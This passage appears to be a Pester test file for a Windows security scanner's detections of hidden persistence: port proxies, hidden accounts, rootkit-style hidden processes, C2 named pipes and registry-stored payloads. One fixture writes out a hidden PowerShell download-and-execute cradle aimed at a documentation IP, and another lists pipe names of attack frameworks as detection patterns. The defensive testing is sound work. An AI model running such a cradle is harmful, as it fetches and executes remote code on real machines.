#Requires -Modules @{ ModuleName = 'Pester'; ModuleVersion = '5.5.0'; MaximumVersion = '5.999.999' }
<#
    Hiding places (1.15.0, src/61_hiding.ps1): the helpers that judge what is read, and the parts of the
    collector with what they read mocked, so these tests are pure; the few that build Windows paths run on
    Windows only. The tests tagged Windows read this PC, only reading, and compare Palisade's answer with
    Windows' own.

        python3 tools/build.py
        Invoke-Pester -Path ./tests/Hiding.Tests.ps1 -Output Detailed
#>

BeforeDiscovery {
    $script:OnWindows = ($env:OS -eq 'Windows_NT')
    $script:HasAppLocker = $script:OnWindows -and [bool](Get-Command -Name 'Get-AppLockerFileInformation' -ErrorAction SilentlyContinue)
}

BeforeAll {
    $script:RepoRoot = Split-Path -Parent $PSScriptRoot
    . (Join-Path $script:RepoRoot 'dist/Palisade.ps1') -EngineOnly
    Initialize-PlState
    # Windows-only cmdlets do not exist in PowerShell 7 on Linux or macOS, and Pester mocks only commands that exist.
    if (-not (Get-Command -Name 'Get-NetTCPConnection' -ErrorAction SilentlyContinue)) {
        function script:Get-NetTCPConnection {
            [CmdletBinding()]
            param()
            throw 'Get-NetTCPConnection is Windows only.'
        }
    }
    if (-not (Get-Command -Name 'Get-NetUDPEndpoint' -ErrorAction SilentlyContinue)) {
        function script:Get-NetUDPEndpoint {
            [CmdletBinding()]
            param()
            throw 'Get-NetUDPEndpoint is Windows only.'
        }
    }
    $script:NewIds = @('PERS-ADS', 'PERS-BITS', 'PERS-BROWSEREXT', 'PERS-DLLHIJACK', 'PERS-EARLYBOOT', 'PERS-EVASION', 'PERS-HIDDENACCT', 'PERS-OFFICE',
        'PERS-PIPES', 'PERS-PORTPROXY', 'PERS-PSPROFILE', 'PERS-REGHIDE', 'PERS-REMOTE', 'PERS-ROOTKIT', 'PERS-SHORTCUTS')
    $script:Parts = @('Get-PlHideBits', 'Get-PlHidePsProfiles', 'Get-PlHideShortcuts', 'Get-PlHideBrowserExt', 'Get-PlHidePortProxy', 'Get-PlHideAccounts',
        'Get-PlHideRemote', 'Get-PlHideStreams', 'Get-PlHideOffice', 'Get-PlHideEarlyBoot', 'Get-PlHideEvasion', 'Get-PlHidePhantomDlls', 'Get-PlHidePipes',
        'Get-PlHideRegistry', 'Get-PlHideRootkit')
    # A PE file as small as the checks allow: MZ, the offset of the PE header at 0x3C, and PE\0\0 there.
    function script:New-TestPe([int]$Length = 1024) {
        $b = New-Object byte[] $Length
        $b[0] = 0x4D; $b[1] = 0x5A
        [BitConverter]::GetBytes([int]0x80).CopyTo($b, 0x3C)
        $b[0x80] = 0x50; $b[0x81] = 0x45
        return , $b
    }
    function script:New-TestRow([string]$Name, [string]$Path, [string]$Created = '2026-12-11T09:00:00') {
        [pscustomobject]@{ Name = $Name; ExecutablePath = $Path; CreationDate = [datetime]$Created }
    }
}

Describe 'Hiding places: a part of the inventory with its own checks (1.15.0)' {
    It 'feeds its checks, has a label in reports and is collected with the other parts' {
        $script:PlInvFeeds.Contains('Hiding') | Should -BeTrue
        foreach ($id in $script:NewIds) { @($script:PlInvFeeds['Hiding']) | Should -Contain $id }
        $script:PlReportAreas['Hiding'] | Should -Be 'Hiding places'
        @($script:PlInvFeeds['Processes']) | Should -Contain 'PERS-MASQUERADE'
        @($script:PlInvFeeds['Drivers']) | Should -Contain 'PERS-VULNDRV'
        @($script:PlInvFeeds['Drivers']) | Should -Contain 'PERS-ROOTKIT'
        @($script:PlInvFeeds['EventLogs']) | Should -Contain 'LOG-CLEARED'
    }
    It 'gives each new check a catalog entry that only reads and is judged from the inventory' {
        foreach ($id in @($script:NewIds + @('PERS-MASQUERADE', 'PERS-VULNDRV', 'LOG-CLEARED'))) {
            $c = Get-PlCheckById -Id $id
            $c | Should -Not -BeNullOrEmpty -Because $id
            [string]$c.eval | Should -Be 'Test-PlInventoryFinding' -Because $id
            @($c.attack).Count | Should -BeGreaterThan 0 -Because $id
            [string]$c.does | Should -Not -BeNullOrEmpty -Because $id
        }
    }
    It 'reads every part although one fails, and marks only the checks of the part that failed' {
        foreach ($f in $script:Parts) { Mock $f { return } }
        Mock Get-PlHideBits { throw 'The BITS service is not running.' }
        Mock Get-PlHidePortProxy { $i = New-PlInvItem -Kind 'Port proxy' -Name 'v4tov4 tcp: */8080 -> 10.0.0.5/3389' -Location 'Test'; Add-PlFinding $i 'PERS-PORTPROXY'; $i }
        $script:Pl.InvErrors = New-PlMap
        $items = @(Get-PlInvHiding)
        $items.Count | Should -Be 1
        # The BITS place rates the programs of its jobs, so RA-RMM is left unanswered too (1.24.2).
        @($script:Pl.InvErrors.Keys | Sort-Object) | Should -Be @('PERS-BITS', 'RA-RMM')
        @($script:Pl.InvErrors['PERS-BITS'])[0] | Should -Match 'BITS jobs, could not be read: The BITS service is not running\.'
        foreach ($f in $script:Parts) { Should -Invoke $f -Times 1 -Exactly }
    }
    It 'stops between parts when the Stop button is pressed' {
        foreach ($f in $script:Parts) { Mock $f { return } }
        Mock Test-PlStopRequested { $true }
        $null = @(Get-PlInvHiding)
        foreach ($f in $script:Parts) { Should -Invoke $f -Times 0 -Exactly }
    }
}

Describe 'Hiding places: what each part judges (1.15.0)' {
    It 'tells a relay from a local port forwarding rule' {
        Mock Get-PlRegSubKeyNames { @('v4tov4') } -ParameterFilter { $Path -eq 'HKLM\SYSTEM\CurrentControlSet\Services\PortProxy' }
        Mock Get-PlRegSubKeyNames { @('tcp') } -ParameterFilter { $Path -like '*\PortProxy\v4tov4' }
        Mock Get-PlRegValues {
            [pscustomobject]@{ Name = '*/8443'; Type = 'String'; Data = '10.0.0.5/3389' }
            [pscustomobject]@{ Name = '127.0.0.1/2222'; Type = 'String'; Data = '172.28.1.2/22' }
        }
        $items = @(Get-PlHidePortProxy)
        $items.Count | Should -Be 2
        $items[0].Severity | Should -Be 'High'
        $items[0].FindingText | Should -Be 'PERS-PORTPROXY'
        $items[0].Actions[0].CheckId | Should -Be 'PERS-PORTPROXY'
        $items[1].Severity | Should -Be 'Medium'
    }
    It 'flags accounts hidden from the sign-in screen and names that end in $' {
        Mock Get-PlLocalUserTable {
            [pscustomobject]@{ Name = 'support'; SID = 'S-1-5-21-1-2-3-1005'; Disabled = $false }
            [pscustomobject]@{ Name = 'svc$'; SID = 'S-1-5-21-1-2-3-1006'; Disabled = $true }
            [pscustomobject]@{ Name = 'Alex'; SID = 'S-1-5-21-1-2-3-1001'; Disabled = $false }
        }
        Mock Get-PlRegValues {
            [pscustomobject]@{ Name = 'support'; Type = 'DWord'; Data = 0 }
            [pscustomobject]@{ Name = 'Alex'; Type = 'DWord'; Data = 1 }
            [pscustomobject]@{ Name = 'gone'; Type = 'DWord'; Data = 0 }
        }
        $items = @(Get-PlHideAccounts)
        @($items | ForEach-Object { '{0}={1}' -f $_.Name, $_.Severity }) | Should -Be @('support=High', 'svc$=Medium')
        $items[0].Actions[0].Title | Should -Be 'Show account support again'
        @($items | Where-Object { $_.FindingText -ne 'PERS-HIDDENACCT' }).Count | Should -Be 0
    }
    It 'flags a Safe Mode shell other than cmd.exe and offers to put cmd.exe back' -Skip:(-not $script:OnWindows) {
        Mock Test-PlOnDisk { $false }
        Mock Get-PlRegSubKeyNames { @() }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; Type = 'String'; Data = 'C:\ProgramData\x\shell.exe' } } -ParameterFilter { $Name -eq 'AlternateShell' }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } } -ParameterFilter { $Name -ne 'AlternateShell' }
        $items = @(Get-PlHideEarlyBoot)
        $items.Count | Should -Be 1
        $items[0].Severity | Should -Be 'High'
        $items[0].Actions[0].Label | Should -Be 'Reset to cmd.exe'
    }
    It 'reads the start options of the kernel, not the boot configuration' {
        Mock Test-PlRegKey { $false }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['100'] = 'a'; $m }
        Mock Get-NetTCPConnection { return }
        Mock Get-NetUDPEndpoint { return }
        Mock Get-PlRegValue { ' TESTSIGNING  NOEXECUTE=OPTIN' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        $items = @(Get-PlHideRootkit)
        $items.Count | Should -Be 1
        $items[0].Severity | Should -Be 'High'
        $items[0].FindingText | Should -Be 'PERS-ROOTKIT'
        Mock Get-PlRegValue { ' NOEXECUTE=OPTIN  NODEBUG' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        @(Get-PlHideRootkit).Count | Should -Be 0
    }
    It 'orders process ids as numbers, whatever order the map keeps them in' {
        $m = New-PlMap; foreach ($k in @('700', '4', '1200', '66', 'x')) { $m[$k] = $true }
        @(Get-PlPidOrder $m.Keys) | Should -Be @('x', '4', '66', '700', '1200')
        @(Get-PlPidOrder @()).Count | Should -Be 0
    }
    It 'flags a process that one list shows twice and the other misses twice, and no other' {
        Mock Test-PlRegKey { $false }
        Mock Get-PlRegValue { ' NOEXECUTE=OPTIN' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        Mock Get-NetTCPConnection { return }
        Mock Get-NetUDPEndpoint { return }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['4'] = 'System'; $m['100'] = 'explorer.exe'; $m['666'] = 'hidden.exe'; $m['700'] = 'short.exe'; $m } -ParameterFilter { $Source -eq 'Wmi' }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['4'] = 'System'; $m['100'] = 'explorer'; $m } -ParameterFilter { $Source -eq 'Process' }
        Mock Test-PlProcessHidden { $true }
        $items = @(Get-PlHideRootkit)
        # 700 is in both WMI reads too, so it counts; a process seen in one read only does not (see below).
        @($items | ForEach-Object { $_.Name }) | Should -Be @('hidden.exe (PID 666)', 'short.exe (PID 700)')
        # Read again by its id, 700 has ended (1.27.0): it started after the first read and ended before the last.
        Mock Test-PlProcessHidden { $ProcessId -ne '700' }
        @(@(Get-PlHideRootkit) | ForEach-Object { $_.Name }) | Should -Be @('hidden.exe (PID 666)')
        Should -Invoke Test-PlProcessHidden -ParameterFilter { $ProcessId -eq '700' -and $Name -eq 'short.exe' }
        $script:WmiRead = 0
        Mock Get-PlProcessIdSet { $script:WmiRead++; $m = New-PlMap; $m['100'] = 'explorer.exe'; if ($script:WmiRead -eq 1) { $m['700'] = 'short.exe' }; $m } -ParameterFilter { $Source -eq 'Wmi' }
        @(Get-PlHideRootkit).Count | Should -Be 0
    }
    It 'reads a process again by its id before calling it hidden: <How>' -ForEach @(
        @{ How = 'this PowerShell lists it now'; Ps = $true; Wmi = 'x.exe'; Fail = $false; Want = $false }
        @{ How = 'it has ended'; Ps = $false; Wmi = ''; Fail = $false; Want = $false }
        @{ How = 'its id now has another process'; Ps = $false; Wmi = 'other.exe'; Fail = $false; Want = $false }
        @{ How = 'WMI still lists it and this PowerShell does not'; Ps = $false; Wmi = 'X.EXE'; Fail = $false; Want = $true }
        @{ How = 'the WMI read fails'; Ps = $false; Wmi = ''; Fail = $true; Want = $true }
    ) {
        $script:PsHas = $Ps; $script:WmiName = $Wmi; $script:WmiFail = $Fail
        Mock Get-Process { if ($script:PsHas) { [pscustomobject]@{ Id = 700; ProcessName = 'x' } } }
        Mock Get-CimInstance { if ($script:WmiFail) { throw 'RPC server unavailable' }; if ($script:WmiName) { [pscustomobject]@{ ProcessId = 700; Name = $script:WmiName } } } -ParameterFilter { $ClassName -eq 'Win32_Process' }
        Test-PlProcessHidden -ProcessId '700' -Name 'x.exe' | Should -Be $Want
        if (-not $Ps) { Should -Invoke Get-CimInstance -Times 1 -Exactly -ParameterFilter { $Filter -eq 'ProcessId = 700' } }
        else { Should -Invoke Get-CimInstance -Times 0 -Exactly -ParameterFilter { $ClassName -eq 'Win32_Process' } }
    }
    It 'takes no process id that is not a number' {
        Mock Get-Process { throw 'not reached' }
        Test-PlProcessHidden -ProcessId 'x' -Name 'a.exe' | Should -BeFalse
    }
    It 'flags a connection of a process that no list shows, read twice' {
        Mock Test-PlRegKey { $false }
        Mock Get-PlRegValue { '' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['100'] = 'svchost.exe'; $m }
        Mock Get-NetTCPConnection { [pscustomobject]@{ State = 'Listen'; OwningProcess = 4242; LocalAddress = '0.0.0.0'; LocalPort = 4444 }; [pscustomobject]@{ State = 'Established'; OwningProcess = 100; LocalAddress = '10.0.0.2'; LocalPort = 50000 } }
        Mock Get-NetUDPEndpoint { return }
        $items = @(Get-PlHideRootkit)
        $items.Count | Should -Be 1
        $items[0].Location | Should -Be 'TCP 0.0.0.0:4444'
    }
    It 'does not report a connection Windows is still closing for a program that has ended: <_>' -ForEach @('FinWait1', 'FinWait2', 'Closing', 'LastAck', 'TimeWait', 'DeleteTCB') {
        # 1.35.1, R-565: such a connection keeps the id of the ended program until the other side is done.
        $script:TcpState = $_; $script:TcpReads = 0
        Mock Test-PlRegKey { $false }
        Mock Get-PlRegValue { '' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['100'] = 'svchost.exe'; $m }
        Mock Get-NetTCPConnection { [pscustomobject]@{ State = $script:TcpState; OwningProcess = 4242; LocalAddress = '10.0.0.2'; LocalPort = 50001 } }
        Mock Get-NetUDPEndpoint { return }
        @(Get-PlHideRootkit).Count | Should -Be 0
        # The second read leaves the same states out: the program was there in the first read and ended before it.
        Mock Get-NetTCPConnection {
            $script:TcpReads++
            [pscustomobject]@{ State = $(if ($script:TcpReads -eq 1) { 'Established' } else { $script:TcpState }); OwningProcess = 4242; LocalAddress = '10.0.0.2'; LocalPort = 50001 }
        }
        @(Get-PlHideRootkit).Count | Should -Be 0
        $script:TcpReads | Should -Be 2
    }
    It 'still reports a connection that a process no list shows holds: <_>' -ForEach @('Established', 'Listen', 'CloseWait', 'SynSent') {
        $script:TcpState = $_
        Mock Test-PlRegKey { $false }
        Mock Get-PlRegValue { '' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['100'] = 'svchost.exe'; $m }
        # A closing connection of the same process comes last and neither hides the open one nor takes its place.
        Mock Get-NetTCPConnection {
            [pscustomobject]@{ State = $script:TcpState; OwningProcess = 4242; LocalAddress = '10.0.0.2'; LocalPort = 50001 }
            [pscustomobject]@{ State = 'FinWait2'; OwningProcess = 4242; LocalAddress = '10.0.0.2'; LocalPort = 50002 }
        }
        Mock Get-NetUDPEndpoint { return }
        $items = @(Get-PlHideRootkit)
        $items.Count | Should -Be 1
        $items[0].Severity | Should -Be 'High'
        $items[0].FindingText | Should -Be 'PERS-ROOTKIT'
        $items[0].Location | Should -Be 'TCP 10.0.0.2:50001'
    }
    It 'still reports a UDP endpoint that a process no list shows holds' {
        Mock Test-PlRegKey { $false }
        Mock Get-PlRegValue { '' } -ParameterFilter { $Name -eq 'SystemStartOptions' }
        Mock Get-PlProcessIdSet { $m = New-PlMap; $m['100'] = 'svchost.exe'; $m }
        Mock Get-NetTCPConnection { return }
        Mock Get-NetUDPEndpoint { [pscustomobject]@{ OwningProcess = 4242; LocalAddress = '0.0.0.0'; LocalPort = 5353 } }
        $items = @(Get-PlHideRootkit)
        $items.Count | Should -Be 1
        $items[0].Severity | Should -Be 'High'
        $items[0].Location | Should -Be 'UDP 0.0.0.0:5353'
    }
    It 'names a state of a connection as Get-NetTCPConnection does' -Skip:(-not $script:OnWindows) {
        # A name spelled another way would leave nothing out, and no other test would show it.
        Import-Module NetTCPIP
        $known = [Enum]::GetNames([Microsoft.PowerShell.Cmdletization.GeneratedTypes.NetTCPConnection.State])
        foreach ($s in @('FinWait1', 'FinWait2', 'Closing', 'LastAck', 'TimeWait', 'DeleteTCB', 'Established', 'Listen', 'CloseWait', 'SynSent')) { $known | Should -Contain $s }
    }
    It 'names the Sigma rule and its authors on each pipe it flags, and leaves stock pipe names alone' {
        $stock = @('InitShutdown', 'lsass', 'ntsvcs', 'scerpc', 'wkssvc', 'spoolss', 'srvsvc', 'epmapper', 'LSM_API_service', 'eventlog', 'atsvc',
            'Winsock2\CatalogChangeListener-3a0-0', 'mojo.5688.1234.123456789012345678', 'PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER', 'GoogleCrashServices\S-1-5-18',
            'PSHost.134000000000000000.1234.DefaultAppDomain.powershell', 'f4c3abcd', 'chrome.sync.1234.5678.98765', 'dotnet-diagnostic-1234-56789-socket')
        @(Get-PlHidePipes -Names $stock).Count | Should -Be 0
        $bad = @('postex_ssh_1a2b', 'MSSE-1234-server', 'gruntsvc', 'f4c3a1', 'wkssvc_1f', 'demoagent_11', 'PoshC2_beacon', '583da945-62af-10e8-4902-a8f205c72b2e', 'msagent_8e')
        $items = @(Get-PlHidePipes -Names $bad)
        @($items | ForEach-Object { $_.Name }) | Should -Be $bad
        foreach ($i in $items) {
            $i.Severity | Should -Be 'High'
            $i.FindingText | Should -Be 'PERS-PIPES'
            $i.Detail | Should -Match 'Matched by the Sigma rule ".+" \([0-9a-f-]{36}\) by .*Florian Roth \(Nextron Systems\).*, Detection Rule License 1\.1\.'
        }
        ($items | Where-Object Name -eq 'gruntsvc').Detail | Should -Match '^Covenant opens a pipe'
        ($items | Where-Object Name -eq '583da945-62af-10e8-4902-a8f205c72b2e').Detail | Should -Match 'Malicious Named Pipe Created" \(fe3ac066-98bb-432a-b1e7-a5229cb39d4a\) by Florian Roth \(Nextron Systems\), blueteam0ps, elhoim'
    }
}

Describe 'Hiding places: what the Windows 10 detections of 1.20.0 added to them' {
    # ACCT-HIDDEN, NET-PORTPROXY, RA-SHADOW and PERS-SAFEBOOT (1.20.0) read the same places as these checks; what
    # they read that the hiding places did not came here in 1.22.0 (docs/REVIEW.md, 1.22.0).
    It 'says whether IP Helper, which applies the port forwarding rules, runs: <Case>' -ForEach @(
        @{ Case = 'running'; Svc = [pscustomobject]@{ Exists = $true; Status = 'Running'; Start = 'Automatic' }; Text = '^The IP Helper service \(iphlpsvc\), which applies the rules, is Running \(start type Automatic\)\. Removing' }
        @{ Case = 'stopped'; Svc = [pscustomobject]@{ Exists = $true; Status = 'Stopped'; Start = 'Manual' }; Text = 'is Stopped \(start type Manual\)\. The rules take effect when it starts\. Removing' }
        @{ Case = 'not installed'; Svc = [pscustomobject]@{ Exists = $false; Status = $null; Start = $null }; Text = 'is not installed: nothing applies them\. Removing' }
    ) {
        $script:IpSvc = $Svc
        Mock Get-PlServiceState { $script:IpSvc }
        Mock Get-PlRegSubKeyNames { @('v4tov4') } -ParameterFilter { $Path -eq 'HKLM\SYSTEM\CurrentControlSet\Services\PortProxy' }
        Mock Get-PlRegSubKeyNames { @('tcp') } -ParameterFilter { $Path -like '*\PortProxy\v4tov4' }
        Mock Get-PlRegValues {
            [pscustomobject]@{ Name = '127.0.0.1/50999'; Type = 'String'; Data = '127.0.0.1/80' }
            [pscustomobject]@{ Name = '127.0.0.1/50998'; Type = 'String'; Data = '127.0.0.1/81' }
        }
        $items = @(Get-PlHidePortProxy)
        $items.Count | Should -Be 2
        foreach ($i in $items) { $i.Detail | Should -Match $Text }
        Should -Invoke Get-PlServiceState -Times 1 -Exactly
    }
    It 'says when a hidden account is a member of Administrators, by its SID or by its path on this PC' {
        Mock Get-PlLocalUserTable {
            [pscustomobject]@{ Name = 'support'; SID = 'S-1-5-21-1-2-3-1005'; Disabled = $false }
            [pscustomobject]@{ Name = 'helpdesk'; SID = 'S-1-5-21-1-2-3-1006'; Disabled = $true }
            [pscustomobject]@{ Name = 'backup'; SID = 'S-1-5-21-1-2-3-1007'; Disabled = $false }
        }
        Mock Get-PlRegValues {
            [pscustomobject]@{ Name = 'support'; Type = 'DWord'; Data = 0 }
            [pscustomobject]@{ Name = 'helpdesk'; Type = 'DWord'; Data = 0 }
            [pscustomobject]@{ Name = 'backup'; Type = 'DWord'; Data = 0 }
        }
        # backup is in the group only as a domain account of the same name, which is another account.
        Mock Get-PlAdminGroupMembers {
            [pscustomobject]@{ Name = 'support'; Path = 'S-1-5-21-1-2-3-1005' }
            [pscustomobject]@{ Name = 'helpdesk'; Path = ('WinNT://WORKGROUP/' + $env:COMPUTERNAME + '/helpdesk') }
            [pscustomobject]@{ Name = 'backup'; Path = 'WinNT://CONTOSO/backup' }
        }
        $items = @(Get-PlHideAccounts)
        @($items | ForEach-Object { '{0}={1}' -f $_.Name, $_.Severity }) | Should -Be @('support=High', 'helpdesk=Medium', 'backup=High')
        @($items[0].ReasonList) -join ' ' | Should -Match 'and it is a member of Administrators'
        @($items[1].ReasonList) -join ' ' | Should -Match '\(it is disabled\), and it is a member of Administrators'
        @($items[2].ReasonList) -join ' ' | Should -Not -Match 'Administrators'
        Should -Invoke Get-PlAdminGroupMembers -Times 1 -Exactly
    }
    It 'reads the shadowing rule of the user policy as well' {
        Mock Get-PlServiceTable { @{} }
        Mock Get-PlProfileDirs { @() }
        Mock Test-PlOnDisk { $false }
        Mock Get-PlRegValue { '' }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = 4 } } -ParameterFilter { $Path -eq 'HKCU\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services' -and $Name -eq 'Shadow' }
        $items = @(Get-PlHideRemote)
        $items.Count | Should -Be 1
        $items[0].Name | Should -Be 'Remote Desktop shadowing without consent (4, user policy)'
        $items[0].Location | Should -Be 'HKCU\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services [Shadow]'
        $items[0].Severity | Should -Be 'Medium'
        $items[0].Actions[0].Title | Should -Be 'Remove the shadowing policy'
    }
    It 'judges a Safe Mode service that svchost.exe hosts by its ServiceDll' -Skip:(-not $script:OnWindows) {
        Mock Test-PlOnDisk { $false }
        Mock Get-PlRegSubKeyNames { @('EvilSvc', 'WinSvc', 'Netlogon.sys') } -ParameterFilter { $Path -like '*\SafeBoot\Minimal' }
        Mock Get-PlRegSubKeyNames { @() } -ParameterFilter { $Path -notlike '*\SafeBoot\Minimal' }
        Mock Get-PlRegValue { $null }
        Mock Get-PlRegValue { '%SystemRoot%\System32\svchost.exe -k netsvcs -p' } -ParameterFilter { $Name -eq 'ImagePath' -and ($Path -like '*\Services\EvilSvc' -or $Path -like '*\Services\WinSvc') }
        Mock Get-PlRegValue { 'C:\ProgramData\Evil\evil.dll' } -ParameterFilter { $Path -like '*\Services\EvilSvc\Parameters' -and $Name -eq 'ServiceDll' }
        Mock Get-PlRegValue { '%SystemRoot%\System32\winsvc.dll' } -ParameterFilter { $Path -like '*\Services\WinSvc' -and $Name -eq 'ServiceDll' }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $false; Type = ''; Data = $null } }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Windows'; Signer = 'Microsoft Windows' } }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = 'Unsigned'; Signer = '' } } -ParameterFilter { $Path -like '*evil.dll' }
        $items = @(Get-PlHideEarlyBoot)
        $items.Count | Should -Be 1
        $items[0].Name | Should -Be 'Safe Mode (Minimal): EvilSvc'
        $items[0].Path | Should -Be 'C:\ProgramData\Evil\evil.dll'
        $items[0].Severity | Should -Be 'High'
        $items[0].FindingText | Should -Be 'PERS-EARLYBOOT'
    }
}

Describe 'Hiding places: the helpers that judge what is read (1.15.0)' {
    It 'tells a name one letter away from another' -ForEach @(
        @{ A = 'scvhost.exe'; B = 'svchost.exe'; Want = $true }
        @{ A = 'svchots.exe'; B = 'svchost.exe'; Want = $true }
        @{ A = 'scvhots.exe'; B = 'svchost.exe'; Want = $false }
        @{ A = 'svhost.exe'; B = 'svchost.exe'; Want = $true }
        @{ A = 'svchosts.exe'; B = 'svchost.exe'; Want = $true }
        @{ A = 'svchast.exe'; B = 'svchost.exe'; Want = $true }
        @{ A = 'svchost.exe'; B = 'svchost.exe'; Want = $false }
        @{ A = 'lsass.exe'; B = 'csrss.exe'; Want = $false }
        @{ A = 'explorer.exe'; B = 'iexplore.exe'; Want = $false }
        @{ A = ('svc' + [char]0xAD + 'host.exe'); B = 'svchost.exe'; Want = $true }
    ) {
        Test-PlOneEditAway -A $A -B $B | Should -Be $Want
    }
    It 'flags a Windows program name in another folder, from the wrong parent, or one letter away' -Skip:(-not $script:OnWindows) {
        $w = [Environment]::GetFolderPath('Windows')
        $sys = Join-Path $w 'System32'
        $svcs = New-TestRow 'services.exe' (Join-Path $sys 'services.exe') '2026-12-11T08:00:00'
        $ok = New-PlInvItem -Kind 'Process' -Name 'svchost.exe' -Path (Join-Path $sys 'svchost.exe')
        Test-PlMasquerade -Item $ok -Row (New-TestRow 'svchost.exe' (Join-Path $sys 'svchost.exe')) -Parent $svcs
        @($ok.Findings).Count | Should -Be 0

        $away = New-PlInvItem -Kind 'Process' -Name 'svchost.exe' -Path 'C:\Users\Public\svchost.exe'
        Test-PlMasquerade -Item $away -Row (New-TestRow 'svchost.exe' 'C:\Users\Public\svchost.exe') -Parent $svcs
        @($away.Findings) | Should -Be @('PERS-MASQUERADE')
        $away.ReasonList -join ' ' | Should -Match 'runs from C:\\Users\\Public'

        $exp = New-TestRow 'explorer.exe' (Join-Path $w 'explorer.exe') '2026-12-11T08:30:00'
        $child = New-PlInvItem -Kind 'Process' -Name 'lsass.exe' -Path (Join-Path $sys 'lsass.exe')
        Test-PlMasquerade -Item $child -Row (New-TestRow 'lsass.exe' (Join-Path $sys 'lsass.exe')) -Parent $exp
        @($child.Findings) | Should -Be @('PERS-MASQUERADE')
        # The parent's id was taken by a later process: the real parent ended, so it says nothing.
        $young = New-PlInvItem -Kind 'Process' -Name 'lsass.exe' -Path (Join-Path $sys 'lsass.exe')
        Test-PlMasquerade -Item $young -Row (New-TestRow 'lsass.exe' (Join-Path $sys 'lsass.exe') '2026-12-11T07:00:00') -Parent $exp
        @($young.Findings).Count | Should -Be 0

        $near = New-PlInvItem -Kind 'Process' -Name 'svhost.exe' -Path 'C:\ProgramData\svhost.exe'
        $near.Origin = 'Unsigned'
        Test-PlMasquerade -Item $near -Row (New-TestRow 'svhost.exe' 'C:\ProgramData\svhost.exe') -Parent $null
        @($near.Findings) | Should -Be @('PERS-MASQUERADE')
        $signed = New-PlInvItem -Kind 'Process' -Name 'svhost.exe' -Path 'C:\ProgramData\svhost.exe'
        $signed.Origin = 'Microsoft'
        Test-PlMasquerade -Item $signed -Row (New-TestRow 'svhost.exe' 'C:\ProgramData\svhost.exe') -Parent $null
        # Signed by somebody: Medium in the Program Files folder of this PC, High in one of that name anywhere else.
        foreach ($x in @(@{ Dir = [Environment]::GetFolderPath('ProgramFiles'); Want = 'Medium' }, @{ Dir = 'Q:\Program Files'; Want = 'High' })) {
            $p = $x.Dir + '\App\svhost.exe'
            $other = New-PlInvItem -Kind 'Process' -Name 'svhost.exe' -Path $p -Command $p
            $other.Origin = 'ThirdParty'; $other.PathClass = 'ProgramFiles'
            Test-PlMasquerade -Item $other -Row (New-TestRow 'svhost.exe' $p) -Parent $null
            [void](Complete-PlInvItem $other)
            $other.Severity | Should -Be $x.Want -Because $p
        }
        @($signed.Findings).Count | Should -Be 0
    }
    It 'finds a program, a program in base64 or hex, and a script stored in the registry, and passes ordinary data' {
        (Test-PlStoredPayload -Data (New-TestPe)).Sev | Should -Be 'High'
        $noPe = New-TestPe; $noPe[0x80] = 0
        Test-PlStoredPayload -Data $noPe | Should -BeNullOrEmpty
        (Test-PlStoredPayload -Data ([Convert]::ToBase64String((New-TestPe 2048)))).Why | Should -Match 'base64'
        (Test-PlStoredPayload -Data (([BitConverter]::ToString((New-TestPe 2048))).Replace('-', ''))).Why | Should -Match 'hexadecimal'
        $cradle = 'powershell -nop -w hidden -enc ' + ('A' * 300) + '; IEX (New-Object Net.WebClient).DownloadString(''http://203.0.113.9/a'')'
        (Test-PlStoredPayload -Data $cradle).Sev | Should -Be 'High'
        (Test-PlStoredPayload -Data ([Convert]::ToBase64String((New-Object byte[] 60000)))).Sev | Should -Be 'Medium'
        $json = '{"items":[' + ((1..400 | ForEach-Object { '{"id":' + $_ + ',"name":"Item ' + $_ + '","on":true}' }) -join ',') + ']}'
        Test-PlStoredPayload -Data $json | Should -BeNullOrEmpty
        Test-PlStoredPayload -Data 'short' | Should -BeNullOrEmpty
        Test-PlStoredPayload -Data 42 | Should -BeNullOrEmpty
    }
    It 'unpacks the LOLDrivers list and finds a driver by either of its hashes' {
        $script:PlVulnDriverIndex = $null
        $ix = Get-PlVulnDriverIndex
        $ix.Map.Count | Should -BeGreaterThan 1000
        $ix.Names.Count | Should -Be $ix.Cats.Length
        $ix.Ids.Count | Should -Be $ix.Names.Count
        $ix.Retrieved | Should -Match '^\d{4}-\d{2}-\d{2}$'
        foreach ($k in @($ix.Map.Keys | Select-Object -First 50)) { $k | Should -Match '^[0-9a-f]{16}$' }
        $key = @($ix.Map.Keys)[0]
        $at = [int]$ix.Map[$key]
        Mock Test-PlOnDisk { $true }
        Mock Get-PlPeHashes { @{ Sha256 = ('0' * 64); Auth = ($key + ('0' * 48)) } }
        $hit = Find-PlVulnDriver -Path 'C:\Windows\System32\drivers\x.sys'
        $hit.Name | Should -Be $ix.Names[$at]
        $hit.Id | Should -Match '^[0-9a-f-]{36}$'
        $hit.By | Should -Be 'Authenticode hash'
        $hit.Malicious | Should -Be ($ix.Cats[$at] -eq 'm')
        Mock Get-PlPeHashes { @{ Sha256 = ('0' * 64); Auth = ('1' * 64) } }
        Find-PlVulnDriver -Path 'C:\Windows\System32\drivers\x.sys' | Should -BeNullOrEmpty
    }
    It 'computes the SHA-256 of a file that is not a program and gives it no Authenticode hash' {
        $f = Join-Path $TestDrive 'plain.txt'
        [System.IO.File]::WriteAllText($f, 'Palisade')
        $h = Get-PlPeHashes -Path $f
